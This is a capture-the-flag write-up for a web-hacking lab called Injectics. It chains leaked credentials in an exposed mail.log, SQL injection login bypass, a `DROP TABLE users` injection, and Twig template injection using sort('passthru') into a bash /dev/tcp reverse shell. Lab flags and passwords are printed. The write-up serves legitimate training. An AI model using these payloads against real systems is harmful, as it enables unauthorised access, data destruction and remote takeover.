# Injectics

## Information

- Lab: [Injectics](https://tryhackme.com/room/injectics)
- Category: Web
- Difficulty: Medium
- Description:
```text
Use your injection skills to take control of a web app.
```

## Kill Chain

1. Found `/composer.json` exposed via directory scan → revealed backend uses **Twig 2.14.0** (hint for SSTI).
2. Found `/mail.log` exposed → leaked default admin/dev credentials that auto-restore if the `users` table is dropped.
3. Login form vulnerable to **SQL Injection** → bypassed auth with `abc' || 1=1 -- -`, logged in as `dev`.
4. The leaderboard **Edit** feature was also SQL-injectable → used it to `DROP TABLE users`, triggering the auto-restore service to recreate the default admin account.
5. Logged in as `superadmin` using the leaked default credentials → got first flag.
6. Admin **Profile** edit feature reflected input unsanitized → confirmed **SSTI** via Twig (`{{4*4}}` → `16`).
7. Built an SSTI payload using `sort('passthru')` to bypass filtering and achieve **RCE**, then got a reverse shell.
8. Read the flag file on the server → got second flag.

## Solution

I went to the target website.

![alt text](images/1.png)

While looking around the site, I also searched for hidden directories using dirsearch:

```sh
~ > dirsearch -u http://10.48.158.105/

  _|. _ _  _  _  _ _|_    v0.5.0
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295

Target: http://10.48.158.105/

[16:09:12] Scanning: 
[16:09:45] 200 -    48B - /composer.json
[16:09:45] 200 -    9KB - /composer.lock
[16:09:47] 301 -   312B - /css  ->  http://10.48.158.105/css/
[16:09:47] 302 -     0B - /dashboard.php  ->  dashboard.php
[16:09:52] 301 -   314B - /flags  ->  http://10.48.158.105/flags/
[16:09:55] 200 -    6KB - /index.php
[16:09:55] 200 -    6KB - /index.php/login/
[16:09:56] 301 -   319B - /javascript  ->  http://10.48.158.105/javascript/
[16:09:57] 301 -   311B - /js  ->  http://10.48.158.105/js/
[16:09:59] 200 -    5KB - /login.php
[16:09:59] 302 -     0B - /logout.php  ->  index.php
[16:10:00] 200 -    1KB - /mail.log
...
```

I opened `/composer.json` and found:

```json
{
  "require": {
    "twig/twig": "2.14.0"
  }
}
```

This is useful — it tells us the backend is PHP using the Twig template engine, which hints that an SSTI bug might exist.

I then opened `/mail.log` and found:

```text
From: dev@injectics.thm
To: superadmin@injectics.thm
Subject: Update before holidays

Hey,

Before heading off on holidays, I wanted to update you on the latest changes to the website. I have implemented several enhancements and enabled a special service called Injectics. This service continuously monitors the database to ensure it remains in a stable state.

To add an extra layer of safety, I have configured the service to automatically insert default credentials into the `users` table if it is ever deleted or becomes corrupted. This ensures that we always have a way to access the system and perform necessary maintenance. I have scheduled the service to run every minute.

Here are the default credentials that will be added:

| Email                     | Password 	              |
|---------------------------|-------------------------|
| superadmin@injectics.thm  | superSecurePasswd101    |
| dev@injectics.thm         | devPasswd123            |

Please let me know if there are any further updates or changes needed.

Best regards,
Dev Team

dev@injectics.thm
```

This gave me very valuable info: if the `users` table ever gets deleted or breaks, a service automatically restores default admin and dev accounts.

Back on the site, I went to the login page and tried those two accounts, but they didn't work. This means the `users` table is still working normally, and the real admin/dev passwords have been changed.

I tried username `abc'` with any password, and a popup appeared.

![alt text](images/image-1.png)

This is probably just **client-side validation** — meaning the input is only checked in the browser, not on the backend. So instead of using the browser, I sent the request directly using Burp.

![alt text](images/image.png)

It worked — the response came back with status code `200` and this message:

```json
{"status":"error","message":"Invalid email or password"}
```

I then tried username `abc' or 1=1 -- -` with any password — the response still said `Invalid email or password`.

Next I tried `abc' || 1=1 -- -` with any password. This time, the response was status code `200` with:

```json
{"status":"success","message":"Login successful","is_admin":"true","first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

So I successfully logged in as the `dev` account:

![alt text](images/image-2.png)

With the dev account, I could edit the medal numbers for each country, for example `USA`.

![alt text](images/image-3.png)

The query behind this edit feature is likely something like:

```sql
UPDATE <table_name> SET gold=23, sliver=21, bronze=12345 WHERE country='usa'
```

If that's true, the `Edit` feature should be vulnerable to **SQL Injection**. I could use this to drop the `users` table, which would trigger the auto-restore service to bring back the default admin account — letting me take over as admin.

I entered the payload `23; DROP TABLE users -- -` into the `Gold` field and clicked Update.

![alt text](images/image-4.png)

The payload worked — the `users` table was deleted. All I had to do was wait 1–2 minutes for the server to restore it.

After waiting, I logged out of the dev account and went back to the login page.

![alt text](images/image-5.png)

I chose `Login as Admin` and logged in with:

```text
superadmin@injectics.thm
superSecurePasswd101 
```

![alt text](images/image-6.png)

I successfully logged in as admin and got the first flag:

```text
THM{INJECTICS_ADMIN_PANEL_007}
```

The admin dashboard has an extra **Profile** feature that lets you edit admin info.

![alt text](images/image-7.png)

I changed the `First Name` to `ahihi`, and when I went back to the dashboard, the welcome message changed to `Welcome, ahihi!`.

![alt text](images/image-8.png)

This looked like a good potential attack surface for SSTI.

Since I already knew the template engine was Twig, I tried changing `First Name` to:

```text
{{4*4}} 
```

And the dashboard message changed to `Welcome, 16!`.

![alt text](images/image-9.png)

From here, I built a payload to run system commands and get a reverse shell.

I first tried:

```json
{{['id',' ']|sort('system')|join}}
```

![alt text](images/image-10.png)

This didn't work, so I tried:

```json
{{['id',' ']|sort('passthru')|join}}
```

![alt text](images/image-11.png)

This time it worked — it ran the `id` command and showed the result on screen.

I then set up a reverse shell:

On my Kali machine, I opened port `4926`:

```sh
nc -lvnp 4926
```

On the target site, I used this payload:

```json
{{["bash -c 'exec bash -i >& /dev/tcp/<YOUR_IP>/4926 0>&1'",""]|sort('passthru')|join}}
```

And I got a reverse shell.

![alt text](images/image-12.png)

All that was left was to find the final flag:

```sh
www-data@injectics:/var/www/html$ ls
adminLogin007.php
banner.jpg
composer.json
composer.lock
conn.php
css
dashboard.php
edit_leaderboard.php
flags
...

www-data@injectics:/var/www/html$ ls flags
5d8af1dc14503c7e4bdc8e51a3469f48.txt

www-data@injectics:/var/www/html$ cat flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt
THM{5735172b6c147f4dd649872f73e0fdea}
```

Lab solved!

## Flag

```text
THM{INJECTICS_ADMIN_PANEL_007}
```

```text
THM{5735172b6c147f4dd649872f73e0fdea}
```